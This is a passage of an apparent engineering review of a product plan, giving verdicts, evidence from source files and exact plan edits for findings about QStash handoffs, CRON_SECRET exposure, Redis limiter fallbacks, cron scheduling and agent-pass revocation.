- What I checked: `src/server/clients/redis.ts:396-418` (`slidingWindowAllow` returns `true` without Redis and on any error); `src/app/api/chat/route.ts:55-67` (only the chat limiter has a per-process fallback, and only when Redis is not configured); plan 5058 (`allowSpend` already falls back to an in-process window); 5546 (bootstrap scratch `bootstrap:<instanceId>` in Redis, restarted from `profile` when missing); CLAUDE.md on production Redis; Q18 (14030) covers only M2's queue Redis.
- Reasoning: Severity is medium, not high: claims are fixed by JR2A-4 and `allowSpend` already degrades. What remains is that the Phase 0 sliding-window limits do nothing on a configured-but-broken Redis, and WP8's multi-slice bootstrap would restart every slice. Whether production gets a working Redis or these move to Postgres (the scratch would be a storage-rule exception) is a product and cost call: O9.
- Fix to apply:
  1. anchor «lives in a Redis scratch key `bootstrap:<instanceId>` with a 6 h TTL, never in the Neon cursor.» → replace with «lives in a Redis scratch key `bootstrap:<instanceId>` with a 6 h TTL, never in the Neon cursor; this needs a working app Redis on the deployment, which production lacks today (owner, O9).»
  2. anchor «Per-instance sliding-window limits (reuse `slidingWindowAllow`, `src/server/clients/redis.ts:396`)» → replace with «Per-instance sliding-window limits (reuse `slidingWindowAllow`, `src/server/clients/redis.ts:396`, which allows everything when Redis is absent or failing, `:401-418`, so each limiter also takes the per-process fallback of `src/app/api/chat/route.ts:55-67` on a Redis error until production Redis works, owner O9)»
  3. Add the O9 row under "Owner decisions surfaced" to 14.3 after O8.


#### JR2A-6: `CRON_SECRET` now travels through Upstash, and a 2-minute continuation token would reject QStash's second retry

Covers: from F-RT-6; merged: F-V31-6, Appendix B row 39 as proposed

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: security
- Plan location: 6.1 3127; 6.4 3220; WP3 5239; 7.13 3983; Appendix B 25.
- What I checked: `src/server/clients/qstash.ts:172-186` (`forwardHeaders: { Authorization: Bearer CRON_SECRET }`), `:287-289` (sent as `Upstash-Forward-Authorization`); `src/app/api/chat/continue/route.ts:51-60`, `src/app/api/cron/trustclaw/continue/route.ts`, `src/app/api/telegram-webhook/continue/route.ts:31-40` (bearer only, no signature check); `src/app/api/cron/qstash/route.ts:24-37` (the signature check production already runs for fires); Upstash retry and security pages (retries at about 12 s and 2 min 28 s; JWT `sub` is the URL, `body` the SHA-256, lifetime 5 minutes). Whether Upstash's console or DLQ shows forwarded headers is UNVERIFIED; that it stores them with the message is not.
- Reasoning: The machine secret that starts agent runs is now held by a processor the plan's inventories omit, and the Phase 0 token as specified (2-minute `exp`) would refuse a legitimate second retry. A separate Appendix B row is not needed: finding 25 is this secret; its text is widened instead (row 39 rejected in JR2A-25).
- Fix to apply:
  1. anchor «QStash signing keys (legacy prompt jobs and the brief's optional exact-window one-shot; never a send, D20)» → replace with «QStash signing keys (every job fire and, since `147d95d`, the chat, cron and Telegram segment handoffs, which Upstash delivers with the `CRON_SECRET` bearer it stores as `Upstash-Forward-Authorization`, `src/server/clients/qstash.ts:172-186`, `:287-289`; a delivery starts continuation segments, which can call send tools in ordinary chats, and Radar's 10-minute tick, whose publish step posts to Slack, `src/server/radar/tick.ts:604-612`; never the M2 executor, D15, O8)»
  2. anchor «| `CRON_SECRET` (gen, one per environment) | app, worker |» → replace with «| `CRON_SECRET` (gen, one per environment) | app, worker, and Upstash, which stores it with every QStash handoff until Phase 0 (WP3) |»
  3. anchor «and the Telegram `update_id` or WhatsApp message id; `exp` is 2 minutes.» → replace with «and the Telegram `update_id` or WhatsApp message id; `exp` is 5 minutes, which covers QStash's two retries at about 12 s and 2 min 28 s (https://upstash.com/docs/qstash/features/retry), and the claim it carries is spent once in Postgres (0.11).»
  4. anchor «The token also carries the run's token tally for the per-run budget (WP0 0.6).» → insert after, as a new bullet on the next line: «- **QStash handoffs carry no machine secret.** `publishSelfPost` (`src/server/clients/qstash.ts:172-186`) forwards the continuation token instead of `CRON_SECRET`, and the four continue routes accept either a valid `Upstash-Signature` for their public URL and body (as `src/app/api/cron/qstash/route.ts:24-37` does) or the bearer of a direct call, the token being required in both cases. The Telegram handoff body carries ids only; the continue route reads the message text from the run's persisted user message.»
  5. anchor «From Phase 2, `src/server/machine-auth.ts`: `authorizeMachinePost(req, rawBody, absoluteUrl)` verifies a QStash signature bound to the URL,» → replace with «From Phase 0 the four `/continue` routes verify a QStash signature on QStash handoffs (WP3); from Phase 2, `src/server/machine-auth.ts`: `authorizeMachinePost(req, rawBody, absoluteUrl)` verifies a QStash signature bound to the URL,»
  6. anchor «The CLI copies the secret to preview and development |» → replace with «The CLI copies the secret to preview and development. Wider since `147d95d`: `publishSelfPost` forwards the secret through Upstash with every chat, cron and Telegram handoff, so Upstash stores it with each message (`src/server/clients/qstash.ts:172-186`, `:287-289`), and the continue routes check only that bearer |»


#### JR2A-7: WP3's `selfUrl` change would make QStash handoffs undeliverable on self-host and on protected previews

Covers: from F-RT-7

- Verdict: ACCEPT
- Severity (judged): Medium
- Category: consistency
- Plan location: WP3 5241; 7.13 3983; 3.10 826.
- What I checked: `src/server/clients/qstash.ts:179` (`destination: selfUrl(a.path)`), `:34-36` (job fires use `NEXT_PUBLIC_APP_URL`); `src/server/clients/self-url.ts:8-13`; `src/app/api/cron/qstash/route.ts:33` (the signature URL is the public URL). WP3's proposed order puts `INTERNAL_APP_URL` first and the preview's own URL outside production; QStash can reach neither an internal address nor a deployment behind Vercel's deployment protection, and the sender has already returned "handed-off".
- Reasoning: The finding-30 fix is right for direct calls and wrong for QStash destinations; two helpers resolve it. On a protected preview the handoff simply stays direct (and a preview's long runs end after about five segments, which is acceptable for previews).
- Fix to apply:
  1. anchor «- **`selfUrl` outside production** (finding 30).» → replace the whole line with «- **`selfUrl` outside production** (finding 30). `src/server/clients/self-url.ts:8-13` prefers `INTERNAL_APP_URL` when set (self-host, WP19), then `https://${VERCEL_URL}` when `VERCEL_ENV` is not `production`, then `VERCEL_PROJECT_PRODUCTION_URL`, then `NEXT_PUBLIC_APP_URL`. Whether Vercel sets `VERCEL_PROJECT_PRODUCTION_URL` on previews is per Vercel's system-environment docs, not re-fetched (UNVERIFIED); the order makes the answer irrelevant. QStash destinations and signature URLs use a second helper, `publicAppUrl(path)`, the deployment's public HTTPS origin: job fires (`src/server/clients/qstash.ts:34-36`, `src/app/api/cron/qstash/route.ts:33`) and segment handoffs, which `publishSelfPost` addresses with `selfUrl` today (`qstash.ts:179`). `publishSelfPost` is used only when `publicAppUrl()` is reachable by QStash (public and not behind deployment protection); otherwise the handoff is direct through `selfUrl`. Radar's self-dispatch (`src/server/radar/runtime.ts:18`) uses `selfUrl`.»
  2. anchor «Every self-call is built with `selfUrl`, including QStash targets and Radar's tick dispatch, which still use `NEXT_PUBLIC_APP_URL` today» → replace with «Every direct self-call is built with `selfUrl`, Radar's tick dispatch included; QStash destinations and signature URLs use `publicAppUrl()` (WP3), because QStash cannot reach an internal address or a protected preview; the job-fire target and Radar's dispatch still use `NEXT_PUBLIC_APP_URL` today»
  3. anchor «The QStash target and its signature URL (`qstash.ts:26`; `cron/qstash/route.ts:33`) and Radar's tick self-dispatch (`src/server/radar/dispatch.ts:57-74`) still use `NEXT_PUBLIC_APP_URL`.» → replace with «The QStash job-fire target and its signature URL (`qstash.ts:34-36`; `cron/qstash/route.ts:33`) and Radar's tick self-dispatch (`src/server/radar/dispatch.ts:57-74`) still use `NEXT_PUBLIC_APP_URL`, while QStash segment handoffs use `selfUrl` (`qstash.ts:179`), so a preview's QStash handoff also reaches production (finding 30).»


#### JR2A-8: Stale QStash fires: the claim matches by id alone, and `485cbf6` removed the deduplication id

Covers: from F-RT-8

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: reliability
- Plan location: 3.5 572; 5.3.8 1888; 7.1 3437; 9.1 4534.
- What I checked: `src/app/api/cron/qstash/route.ts:61-73` (claim on `id`, `enabled` and an unlocked or stale lock; it nulls `nextRunAt`); `src/server/clients/qstash.ts:61-77` (no dedup id since `485cbf6`), `:108-130` (`cancelScheduledFire` ignores the DELETE's status and always clears `qstashMessageId`); `src/app/api/cron/trustclaw/route.ts:224-232` (chain-heal touches only rows with a null message id). A cancel that failed leaves the old message live, and when it fires the job is unlocked, so it runs off schedule; the brief posts twice. Production now runs outward-acting jobs this way (SDR enrolment, `docs/sdr-go-live.md:9`).
- Reasoning: The plan already has the right check but scoped it to the brief in M1; every kind needs it now. The reviewer's "within 2 minutes of now" would drop legitimately late deliveries (QStash retries land up to about 2 min 40 s late and the route answers 200, so the fire would be lost until the sweep); "set and not in the future, with one minute of clock skew" is enough because the claim nulls `nextRunAt` and finalize moves it forward. Keeping `qstashMessageId` after a failed cancel does not help, because `scheduleNextFire` overwrites it with the new message's id at once; that half is dropped.
- Fix to apply:
  1. anchor «a QStash one-shot per job (`src/server/clients/qstash.ts:35-96`, dedup id `${jobId}:${nextRunAt}`)» → replace with «a QStash one-shot per job (`src/server/clients/qstash.ts:44-102`, published with no deduplication id since `485cbf6`; `cancelScheduledFire` clears `qstashMessageId` whatever the DELETE answered, `:108-130`)»
  2. anchor «the QStash route's claim, which also requires `nextRunAt <= now()` (today it claims by id alone, `cron/qstash/route.ts:61-73`, so a stale one-shot left by a time change could post a second brief);» → replace with «the QStash route's claim, which also requires `nextRunAt` to be set and `nextRunAt <= now() + 60 s` (today it claims by id alone, `cron/qstash/route.ts:61-73`, so a one-shot left by a time change or by a cancel that failed runs the job off schedule, a second brief included); the check lands in Phase 0 for every job kind (9.1);»
  3. anchor «| M1: promised window, late rule, `nextRunAt` in the QStash claim (5.3.8); M2: the worker's tick |» → replace with «| Phase 0: `nextRunAt` in the QStash claim for every kind (9.1); M1: promised window, late rule (5.3.8); M2: the worker's tick |»
  4. anchor «explicit BullMQ options (`lockDuration`, `maxStalledCount: 0`; `src/server/clients/job-queue.ts:132-138`); a worker boot self-check.» → insert after, as a new bullet (after JR2A-2's): «- The QStash route claims a job only when `nextRunAt` is set and no later than one minute from now, and otherwise answers 200 without running it, for every job kind (`src/app/api/cron/qstash/route.ts:61-73`; production fires every job through it since 2026-10-30, and `485cbf6` dropped the deduplication id).»


#### JR2A-9: A QStash handoff is retried and can fail silently; "handoffs are never retried" is false

Covers: from F-RT-9

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: reliability
- Plan location: D25 122; 3.8 746; 7.5 3557, 3560; 7.8 3721; WP3 (new bullet after 5240).
- What I checked: `src/server/clients/qstash.ts:182` (`retries: 2`); `src/app/api/chat/drive-run.ts:270-280` and `run-single-job.ts:536-543` (the sender returns "handed-off" once QStash accepts); `src/app/api/chat/continue/route.ts:76-87` (the stop check is Redis-only, `src/server/clients/redis.ts:149-154` returns false without Redis; a moved claim answers 409); `agent/run-registry.ts:84-163` (`markRunStopped` moves the claim to a marker that only the run's driver or `markRunEnded` clears); `src/app/api/chat/stop/route.ts:58-71` (waits at most 8 s, then answers). A Stop that lands between publish and delivery therefore leaves the marker until `RUN_STALE_MS`; a cron handoff that ends in the DLQ leaves the job locked with `nextRunAt` null and the `CronRun` "running" until the daily sweep (`src/app/api/cron/trustclaw/route.ts:90-117`, `:134-153`).
- Reasoning: All three problems are real; the window for the Stop case is short (QStash usually delivers within a second), so medium. The reviewer's failure-callback fix is supported by Upstash's documented `Upstash-Failure-Callback`; answering 200 for a stale or stopped claim also stops useless retries. I put the code items in WP3 (Phase 0) because the behaviour is live.
- Fix to apply:
  1. anchor «- **Segment handoffs are never retried.** The handoff request has a 20 s timeout (`src/app/api/chat/drive-run.ts:32`);» → replace with «- **Direct segment handoffs are never retried; QStash handoffs are retried by QStash only.** Since `147d95d` a handoff goes through QStash with `Upstash-Retries: 2` (`src/server/clients/qstash.ts:182`), each delivery fenced by the continue route's claim check, and the sender reports `handed-off` once QStash accepts it; an undeliverable one is settled by a failure callback (WP3). A direct handoff request has a 20 s timeout (`src/app/api/chat/drive-run.ts:32`);»
  2. anchor «and a failed segment handoff is never retried automatically.» → replace with «and a failed direct segment handoff is never retried automatically; a QStash handoff is retried only by QStash, at most twice, and fenced by the continue route (7.5).»
  3. anchor «A failed segment handoff posts a notice and is never retried (`drive-run.ts:205-215`; `SEGMENT_NOTICES.handoffFailed`).» → replace with «A failed direct segment handoff posts a notice and is never retried (`drive-run.ts:205-215`; `SEGMENT_NOTICES.handoffFailed`); a QStash handoff (`147d95d`) is retried twice by QStash, and one that never arrives leaves the chat busy until `RUN_STALE_MS` and a cron job locked until the next daily sweep.»
  4. anchor «- QStash retries (`Upstash-Retries: 3`, `qstash.ts:64`) apply to legacy prompt jobs and to the brief's optional one-shot,» → replace the whole line with «- QStash retries apply to job fires (`Upstash-Retries: 3`, `qstash.ts:69`), whose claim makes a retried delivery a no-op while the job is locked, and since `147d95d` to segment handoffs (`Upstash-Retries: 2`, `:182`), which the continue routes fence; QStash never starts the M2 executor (D15, O8).»
  5. anchor «its handoff request times out at 20 s, inside both the 5-minute conversation window and the 10-minute cron window.» → replace with «its direct handoff request times out at 20 s, inside both the 5-minute conversation window and the 10-minute cron window; a QStash handoff can arrive up to about 2 min 40 s after publish (retries at about 12 s and 2 min 28 s, https://upstash.com/docs/qstash/features/retry), and `handOffRun` and `handOffCronLock` refuse it once the claim has moved.»
  6. anchor «local test scripts send `CRON_SECRET` from `.env`.» → insert after, as a new bullet on the next line: «- **QStash handoff failures.** `publishSelfPost` (`src/server/clients/qstash.ts:172-186`) sets `Upstash-Failure-Callback` to a signature-verified route that settles the chain as `handoffFailed` (chat: the notice and the claim released; cron: `finalizeFailure` and the lock released; Telegram: the pause notice), per https://upstash.com/docs/qstash/features/callbacks. The chat and cron continue routes answer 200 with `{ continued: false }` for a stale or stopped claim instead of 409, and the chat route clears a stop marker left on the previous claim (`markRunEnded`, `agent/run-registry.ts:138-163`), so a Stop that lands between publish and delivery no longer leaves the chat busy for 5 minutes.»


#### JR2A-10: QStash fires bypass the per-account queue, and a queued job's history window takes in the previous job's turns

Covers: from F-RT-10

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: reliability
- Plan location: 4.1 960; 9.1 4534; 4.2 item 10 981.
- What I checked: `src/app/api/cron/trustclaw/route.ts:171-207` (only the sweep builds `queueList`); `src/app/api/cron/qstash/route.ts:78-84` (`runSingleCronJob` with no queue); `src/server/cron/dispatch.ts:23-29` (lookahead 0 with QStash, so production's fires are almost all QStash's), `:43-48` (the queue exists because a burst of one account's jobs hit the provider's rate limit together); `src/server/cron/run-single-job.ts:356` (`historySince: now - 60 s`); `agent/context/build-context.ts:132-143` (only unanswered turns are dropped). The SDR schedule (`docs/sdr-go-live.md:9-11`) has overlapping runs of one account (6:00 to 8:30 outbound beside the 7:15 hourly watch).
- Reasoning: CLAUDE.md's "one account's jobs run one at a time" holds only on the sweep path; production runs the other path. Re-publishing a fire whose instance holds a fresh job lock restores the queue's intent without a new table. The history window should start at the run's own first row.
- Fix to apply:
  1. anchor «| QStash fires bypass the worker | `qstash/route.ts:78-84` | 0 | 9.1 |» → replace with «| QStash fires bypass the worker and each account's queue, so one account's jobs run concurrently again on the production path (`d04bbb9` builds queues only in the sweep) | `qstash/route.ts:78-84`; `src/server/cron/dispatch.ts:43-100` | 0 | 9.1 |»
  2. anchor «explicit BullMQ options (`lockDuration`, `maxStalledCount: 0`; `src/server/clients/job-queue.ts:132-138`); a worker boot self-check.» → insert after, as a new bullet (after JR2A-8's): «- The QStash route re-publishes a fire 2 minutes later, without running it, while another job of the same instance holds a fresh lock, so one account's jobs run one at a time on the QStash path as on the sweep's queue (`src/server/cron/dispatch.ts:43-48`); a cron run loads history from its own first user row, not from 60 s before it starts (`src/server/cron/run-single-job.ts:356`), so a queued job never reads the previous job's turns.»
  3. anchor «Orphaned runs never count toward auto-pause, QStash fires bypass the worker,» → replace with «Orphaned runs never count toward auto-pause, QStash fires bypass the worker and each account's queue,»


#### JR2A-11: `d04bbb9` and `ce4b1d5` shipped items the plan lists as open

Covers: from F-RT-12

- Verdict: ACCEPT
- Severity (judged): Low
- Category: partly-shipped
- Plan location: 3.1 413, 420, 438, 440; 7.1 3438-3440, 3452; 7.5 3551.
- What I checked: `agent/step-parts.ts:5-31` (`output-error`, `errorText`, `INTERRUPTED_TOOL_ERROR`); `agent/setup.ts:684-688` (`maxRetries: 4`); `agent/run-registry.ts:84-163` and `src/app/api/chat/stop/route.ts:58-71` (DB stop marker); `src/server/radar/tick.ts:250-268` (Radar `sending` reaper); `src/server/api/routers/radar/requestDraft.ts:17`, `:99-133` (100 s budget, claim released; still `after()`); `smoke-break/rounds.ts:97`, `judge.ts:60` (`maxRetries: 1`).
- Reasoning: Each is shipped as the reviewer says; 7.9 and 7.5 keep only what is still missing.
- Fix to apply:
  1. anchor «| Redis flag polled every 1 s, watching this and the previous claim (`drive-run.ts:72-88`) |» → replace with «| a DB stop marker (the claim minus 1 ms) polled every 1.5 s, plus a Redis flag where Redis works, watching this and the previous claim (`ce4b1d5`; `agent/run-registry.ts:84-131`; `drive-run.ts:249-259`) |»
  2. anchor «only the AI SDK default of 2 retries on the same model applies (`node_modules/ai/dist/index.d.ts:652-654`).» → replace with «agent runs retry 4 times on the same model since `d04bbb9` (`agent/setup.ts:688`).»
  3. anchor «4. A tool call with no result is stored as `input-available` with output `{}` (`step-parts.ts:23-31`),» → replace the whole line with «4. Since `d04bbb9` a failed or interrupted tool call is stored as `output-error` with `errorText` (`step-parts.ts:5-31`), and `reconstructMessages` replays it as `{ error }` (`build-context.ts:266-270`); it carries no error class and no `abandoned` state (7.9).»
  4. anchor «Stop (`src/app/api/chat/stop/route.ts`) aborts a run in the same process or sets a Redis flag that the driver polls.» → replace with «Stop (`src/app/api/chat/stop/route.ts`) aborts a run in the same process or, since `ce4b1d5`, moves the claim to a stop marker that the driver polls in the database every 1.5 s, with a Redis flag as a fast path where Redis works (`agent/run-registry.ts:84-131`; `src/app/api/chat/stop/route.ts:58-71`).»
  5. anchor «| The chat agent sets no `maxRetries` and has no fallback (`agent/setup.ts:618-632`) | SDK retries stack on ours; a provider outage fails the run | 7.5, 7.6 (Phase 2) |» → replace with «| The chat agent sets `maxRetries: 4` since `d04bbb9` and has no fallback (`agent/setup.ts:684-688`) | SDK retries stack on ours; a provider outage fails the run | 7.5, 7.6 (Phase 2), starting from 4 |»
  6. anchor «| Errored tools persist as `input-available` with `{}` (`agent/step-parts.ts:22-31`) | Failures replay as empty successes | 7.9 (Phase 2) |» → replace with «| Shipped `d04bbb9`: a failed or interrupted call persists as `output-error` with `errorText` and replays as `{ error }` (`agent/step-parts.ts:5-31`; `agent/context/build-context.ts:266-270`) | Failures carry no error class and no `abandoned` state | 7.9 (Phase 2): `classifyError` fields and `abandoned` on top of the shipped state |»
  7. anchor «| Radar executes approved actions inside the tRPC mutation and has no reaper for `sending` rows» → replace the whole line with «| Radar executes approved actions inside the tRPC mutation (`src/server/api/routers/radar/approveAction.ts:11-23`; `radar/actions.ts:461-537`); since `d04bbb9` Radar's tick reaps `sending` rows, released to `approved` when the send never started and `unknown` when `sendingAt` is set (`src/server/radar/tick.ts:250-268`) | A row released to `approved` waits for a person; there is no confirm retry | M2: the protocol extraction gives Radar the confirm retry and moves the shipped reaper into the shared protocol (7.7) |»
  8. anchor «| Radar's `requestDraft` runs an unsegmented `runAgent` in `after()` (`src/server/api/routers/radar/requestDraft.ts:93-117`) |» → replace the whole line with «| Radar's `requestDraft` runs an unsegmented `runAgent` in `after()` (`src/server/api/routers/radar/requestDraft.ts:99-133`), aborted at 100 s with its claim released since `d04bbb9` (`:17`, `:103-107`) | A draft that needs more than 100 s fails with a notice instead of being killed | Not planned in Phase 1; Radar-only, behind its flag (D35; 7.16) |»
  9. anchor «Today the AI SDK's default `maxRetries: 2` is active on every call except the Radar judge, meeting prep and the brief's mail sorting, which set 0, and the smoke break, which sets 1» → replace with «Since `d04bbb9` every agent run sets `maxRetries: 4` (`agent/setup.ts:688`), and the AI SDK's default of 2 applies to the other calls except the Radar judge, meeting prep and the brief's mail sorting, which set 0, and the smoke break, which sets 1»
  10. anchor «and `src/server/office/smoke-break/run.ts:236`, `:438` at `bb9c90c`)» → replace with «and `src/server/office/smoke-break/rounds.ts:97`, `judge.ts:60`)»


#### JR2A-12: On Vercel without QStash or the worker, `d04bbb9`'s lookahead runs a brief up to 23 hours early

Covers: from F-RT-13; merged: F-V31-10

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Low
- Category: correctness
- Plan location: 5.3.8 late rule 1889; WP10 5630; table T row 1 (handled in JR2A-1).
- What I checked: `src/server/cron/dispatch.ts:17-41` (23-hour lookahead only when on Vercel with neither QStash nor the worker; `nextRunAfterRun`), `:102-124` (`releaseQueuedJob` recomputes `nextRunAt` without the brief offset); `src/app/api/cron/trustclaw/route.ts:90-117` (claims `nextRunAt <= now + lookahead` and runs at once); `run-single-job.ts:704`, `:754` (`nextRunAfterRun` in finalize).
- Reasoning: Not production (which has QStash), but every CLI fork on Vercel without QStash would post the wrong day's brief. The late rule catches late briefs only. Table T's row 1 text is fixed in JR2A-1; WP10 gains the exclusion and the new `nextRunAt` writers.
- Fix to apply:
  1. anchor «On a deployment with only the daily sweep, the promised window is the sweep's hour, so the sweep itself is on time.» → replace with «On a deployment with only the daily sweep, the promised window is the sweep's hour, so the sweep itself is on time; since `d04bbb9` that sweep also claims every job due within the next 23 hours and runs it at once (`src/server/cron/dispatch.ts:17-29`, `src/app/api/cron/trustclaw/route.ts:90-117`), which would run a 07:00 Berlin brief the afternoon before, so `assistant_brief` jobs are excluded from the lookahead and `prepareBriefRun` takes its day from the claimed occurrence (WP10).»
  2. anchor «`src/app/api/cron/trustclaw/route.ts:117` and `:209`: `nextRunAt` comes from `nextRunAtFor(job)`, so the offset holds on every later day, not only the first.» → replace with «`src/app/api/cron/trustclaw/route.ts:117` and `:209`: `nextRunAt` comes from `nextRunAtFor(job)`, so the offset holds on every later day, not only the first; so do the writers `d04bbb9` added, `nextRunAfterRun` (`src/server/cron/dispatch.ts:33-41`, called at `run-single-job.ts:704` and `:754`) and `releaseQueuedJob` (`dispatch.ts:102-124`). `runCronSweep` keeps the 23-hour lookahead for `agent` jobs only, and `prepareBriefRun` takes its day from the claimed occurrence (`scheduledFor`).»


#### JR2A-13: QStash now carries Telegram text and the machine secret, and triggers runs; the processor inventory says otherwise

Covers: from F-RT-14

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Low
- Category: privacy
- Plan location: 6.6 3264; 6.1 3127 (fixed in JR2A-6).
- What I checked: `src/app/api/telegram-webhook/telegram-segment.ts:269-289` (body holds `text`, `chatId`, `sentText`); `qstash.ts:183`; Radar tick install (`src/server/radar/schedules.ts:32-60`, `src/app/api/radar/scan/route.ts:69`) and its publish step (`src/server/radar/tick.ts:604-612`). Telegram answers 503 in production (14.4), so the text point is latent; the secret and the triggers are live.
- Reasoning: The inventory row is wrong today. The reviewer's "carry ids only" alternative is adopted as the WP3 change (JR2A-6 fix 4), which shrinks what Upstash stores.
- Fix to apply:
  1. anchor «| Upstash Redis and QStash (cloud) | stream buffers, segment claims, BullMQ job payloads (ids only for sends), QStash bodies for legacy prompt jobs |» → replace with «| Upstash Redis and QStash (cloud; QStash in production since 2026-10-30) | stream buffers, segment claims, BullMQ job payloads (ids only for sends), QStash bodies: job ids for every fire, chat and cron handoff ids, Telegram continuation bodies with the user's message text and chat id until WP3 makes them ids only (`src/app/api/telegram-webhook/telegram-segment.ts:269-289`), and the forwarded `CRON_SECRET` header until Phase 0 |»


#### JR2A-14: QStash is a silent single point of failure, and its plan tier is unknown

Covers: from F-RT-15

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: reliability
- Plan location: 7.1 3447; 15 (new row); O7.
- What I checked: `src/server/clients/qstash.ts:78-85`, `:97-101`, `:305-319` (failures logged and swallowed; `publishSelfPost` returns false and the caller falls back to a direct self-call); `git show 485cbf6` (one SDR task "missed every run on Nov 3" without any alert); Upstash pricing (Free 1,000 a day, retries billed). Production's Upstash plan is UNVERIFIED.
- Reasoning: Every fire and handoff now depends on QStash, and both failure modes are invisible; 7.1 schedules the alert for M2 and Phase 2, which is too late for a live dependency. The tier is an owner call, folded into O7.
- Fix to apply:
  1. anchor «| `scheduleNextFire` logs and swallows QStash failures (`src/server/clients/qstash.ts:72-78`, `:91-95`) |» → replace the whole line with «| `scheduleNextFire` and `publishQstashMessage` log and swallow QStash failures (`src/server/clients/qstash.ts:78-85`, `:97-101`, `:305-319`) | Silent fall-back: a fire waits for the 14:00 UTC sweep (a scheduled task missed every run on 2026-11-03 this way, `485cbf6`), and a handoff falls back to a direct self-call that Vercel ends after about five segments | M1: a QStash publish-failure and usage counter in the status script with an owner alert (O7); 7.10 (Phase 2: `OpsEvent`) |»
  2. anchor «| One shared `CRON_SECRET` starts agent runs, and previews address production | Medium / high |» → replace with «| QStash is a silent single point of failure for scheduling and long runs: publish failures and quota refusals fall back without a signal | Medium / medium | A publish-failure and usage counter with an owner alert (M1); a failure callback for handoffs (WP3); the daily sweep as backstop; the plan tier (O7) |
| One shared `CRON_SECRET` starts agent runs, and previews address production | Medium / high |»


#### JR2A-15: QStash handoffs made the 30-segment spend multiplier real

Covers: from F-RT-16

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: security (cost)
- Plan location: Appendix B 17; 4.2 item 3.
- What I checked: `git show 147d95d` (chains died at about five segments before it); `agent/run-segments.ts:15-20` (30 segments); `docs/sdr-go-live.md:32` (about 1.2M tokens per outbound run, 12M-15M a day on the owner's own instance).
- Reasoning: The status change is true and belongs in the finding. "Make the per-run budget the first Phase 0 item" is a sequencing call already covered by WP0 0.6; not adopted as a plan edit.
- Fix to apply:
  1. anchor «The web limiter counts the first request only; Telegram, WhatsApp, cron and continuations have no limit |» → replace with «The web limiter counts the first request only; Telegram, WhatsApp, cron and continuations have no limit. Live in full since `147d95d` (2026-10-30): on Vercel a chain of direct self-calls had ended with 508 after about five segments, and QStash handoffs now let a chat, cron or Telegram run reach all 30 |»
  2. anchor «and segments let one message or cron fire chain 30 segments (findings 3, 17).» → replace with «and segments let one message or cron fire chain 30 segments, which QStash handoffs made reachable in production on 2026-10-30 (findings 3, 17).»


#### JR2A-16: Agent passes replaced the feed token; every v3.1 sentence about the token, the canonical wording

Covers: from F-V31-16 rows 25, 3225, 3310, 3316, 3329, 4156, 4259, 4473, 4568, 5072, 5691; merged: F-V31-7 (pass half), F-V31-8 (limiter half), F-SP-14, F-SP-15 (the 6.4 sentence JR2B-22 asks for), F-MEM-8, F-MEM-9, F-MEM-10; sent here by JR2B-31

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: correctness / privacy
- Plan location: memo 25; 6.4 3225; 6.7 3310, 3313, 3316, 3329; 8.x 4156, 4259, 4473; 9.1 Spend; 9.3 4568; AC12.5 4860; WP0 5072; WP11 5657, 5658, 5691; WP14 5773; 11.6.6 9363, 9369, 9376; WP53 9745, 9747.
- What I checked: `prisma/migrations/20261029090000_office_spaces/migration.sql:1-40` (creates `office_agent_pass`, copies each feed token into a pass, drops `office_feed.tokenHash` and `tokenHint`); `prisma/schema.prisma:1390-1414` (`OfficeFeed`, no token), `:1572-1589` (`OfficeAgentPass`, cascades only from `User`); `src/server/office/agent-pass.ts:11-142` (sha256, scopes `report`/`read`, 90-day idle expiry, 5 s interval, revoke); `src/server/api/routers/office/createAgentPass.ts:8-15` (no per-user cap); `src/server/office/memory-ingest.ts:41-43` (`minIntervalMs: 0`), `:96-144` (`mirrorMemoryItems`); `memory-payload.ts:10-11` (100 items, 2 MB); `src/app/api/office/feed/route.ts:34-56` (`mirrorLinesIntoSpaces` runs outside `if (instance)`); `src/app/api/office/memory/route.ts:29-36`; `deleteInstance.ts:6-48` (touches neither `office_feed` nor passes); `src/server/office/spaces/bot-lines.ts:20-70`. `feed-token.ts` still exists and supplies the hashing (`agent-pass.ts:4`).
- Reasoning: Every "deleting `office_feed` revokes the token" sentence is false since `d12bb83`, so WP11 as written would leave every pass valid after a reset, and a later push would recreate the feed row, write `gb_*` items and mirror lines into spaces. The memory route has no limit at all, and a per-pass key multiplies with unlimited passes, so limits key on the user. The blast radius now crosses tenants through spaces with sharing on. Classification of `gb_*` (taint) is R2-B's; this verdict changes only credentials, limits, writers and deletion.
- Fix to apply:
  1. anchor «with a per-user `office_` token stored as a sha256 hash (`OfficeFeed`)» → replace with «with an agent pass (`office_agent_pass`, `d12bb83`: any number per user, created in Office › Bring an agent, shown once, sha256 only, scope `report`, expiring 90 days after last use, revocable; `src/server/office/agent-pass.ts:11-142`), which since `fea0124` also pushes up to 100 items per call into the user's collection (`POST /api/office/memory`)»
  2. anchor «| `office_` feed tokens (one per user; only the sha256 is stored, `OfficeFeed.tokenHash`, `src/server/office/feed-token.ts`) | app |» → replace the whole line with «| Agent passes (`office_agent_pass`, `d12bb83`: any number per user, sha256 only, scope `report` with `read` reserved, expiring 90 days after last use, revocable; `src/server/office/agent-pass.ts:11-142`) | app | push bot status into that user's Office floor and HydraDB collection, and up to 100 items per call into the collection as `gb_*` documents (`POST /api/office/memory`); a pass also writes into other tenants' context: lines it pushes reach every space where the user seated that bot with sharing on (`src/server/office/spaces/bot-lines.ts:20-37`), where other members' `space_search`, space nights and morning emails read them | revoke in Office › Agents you brought; one pass per agent |»
  3. anchor «the user's `office_feed` row (keyed by the user: its pushed snapshot and a feed token that still authenticates)» → replace with «the user's `office_feed` row (its pushed snapshot) and `office_agent_pass` rows (keyed by the user: every pass still authenticates, and a push re-creates `office_feed`, writes `gb_*` items into whatever instance the user has and mirrors lines into every space with a sharing seat, `src/app/api/office/feed/route.ts:34-56`), the user's memberships, seats and shared items in other people's spaces, and the spaces the user owns with their collections (`prisma/schema.prisma:1458-1589`)»
